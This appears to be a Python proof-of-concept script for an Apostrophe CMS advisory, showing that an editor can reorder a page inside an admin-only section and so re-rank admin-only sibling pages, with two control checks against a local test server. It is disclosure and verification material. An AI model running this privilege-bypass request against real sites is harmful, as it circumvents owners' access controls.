"""R54 known-answer proof (Apostrophe, GHSA-2jrp-qc93-h2j8 / CVE-2026-113655).
A logged-in editor reorders their own ordinary page ("Board notices") within its current parent,
the admin-only "Board" section (type board-page, editRole/publishRole admin). move() checks the
destination parent only on cross-parent moves, so the same-parent reorder is accepted and its
peer nudge re-ranks the admin-only sibling pages "Board minutes" and "Board members".
Controls: the editor cannot edit an admin-only page directly, and cannot move a page into the
Board section from elsewhere (the first fix). usage: python3 -I R54.py http://127.0.0.1:3000"""
import json, sys, urllib.error, urllib.request

B = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:3000'


def call(method, path, body=None, token=None):
    headers = {'Content-Type': 'application/json'}
    if token:
        headers['Authorization'] = 'Bearer ' + token
    req = urllib.request.Request(B + path, method=method, headers=headers,
                                 data=json.dumps(body).encode() if body is not None else None)
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            return r.status, json.loads(r.read() or b'null')
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:200].decode(errors='replace')


def tree(token):
    s, r = call('GET', '/api/v1/@apostrophecms/page?all=1&flat=1&aposMode=draft', token=token)
    assert s == 200, (s, r)
    return {p['title']: p for p in r['results']}


def fail(msg):
    print('PROOF: FAIL -', msg)
    sys.exit(1)


s, r = call('POST', '/api/v1/@apostrophecms/login/login',
            {'username': 'editor', 'password': 'Local-test-only-0001!', 'session': False})
if s != 200 or 'token' not in r:
    fail(f'editor login: {s} {r}')
tok = r['token']
t = tree(tok)
board, minutes, members, notices, spring = (t[k] for k in ('Board', 'Board minutes', 'Board members', 'Board notices', 'Spring update'))
print('editor rights: Board _create =', board.get('_create'), '| Board minutes _edit =', minutes.get('_edit'),
      '| Board notices _edit =', notices.get('_edit'))
if board.get('_create') or minutes.get('_edit') or not notices.get('_edit'):
    fail('seed is not as expected (editor must not hold create on Board or edit on Board minutes)')
before = {k: t[k]['rank'] for k in ('Board minutes', 'Board members', 'Board notices')}
print('ranks before:', before)

# Control 1: the editor may not edit an admin-only page directly.
s, r = call('PATCH', f"/api/v1/@apostrophecms/page/{minutes['_id']}", {'title': 'Edited by editor'}, tok)
print('control 1, PATCH title of "Board minutes":', s)
if s < 400 or tree(tok)['Board minutes']['title'] != 'Board minutes':
    fail('control 1: the editor could edit an admin-only page directly; the setup is wrong')

# Control 2: the editor may not move a page into the Board section from elsewhere (cross-parent move).
s, r = call('PATCH', f"/api/v1/@apostrophecms/page/{spring['_id']}",
            {'_targetId': board['_id'], '_position': 'firstChild'}, tok)
t = tree(tok)
print('control 2, move "Spring update" into Board:', s, '| its path now under Board:', board['aposDocId'] in t['Spring update']['path'])
if s < 400 or board['aposDocId'] in t['Spring update']['path'] or t['Board minutes']['rank'] != before['Board minutes']:
    fail('control 2: a cross-parent move into the admin-only section was accepted')

# The bug: reorder "Board notices" to first place within its own parent, the admin-only Board section.
s, r = call('PATCH', f"/api/v1/@apostrophecms/page/{notices['_id']}",
            {'_targetId': board['_id'], '_position': 'firstChild'}, tok)
t = tree(tok)
after = {k: t[k]['rank'] for k in before}
print('same-parent reorder of "Board notices" to firstChild of Board:', s)
print('ranks after:', after)
if s == 200 and after['Board minutes'] != before['Board minutes'] and after['Board members'] != before['Board members']:
    print('The editor, who holds no edit or create right on the Board section or its board pages, '
          're-ranked the admin-only pages "Board minutes" and "Board members".')
    print('PROOF: OK')
    sys.exit(0)
fail(f'reorder refused or no admin-only sibling re-ranked (status {s}: {r if s != 200 else ""})')
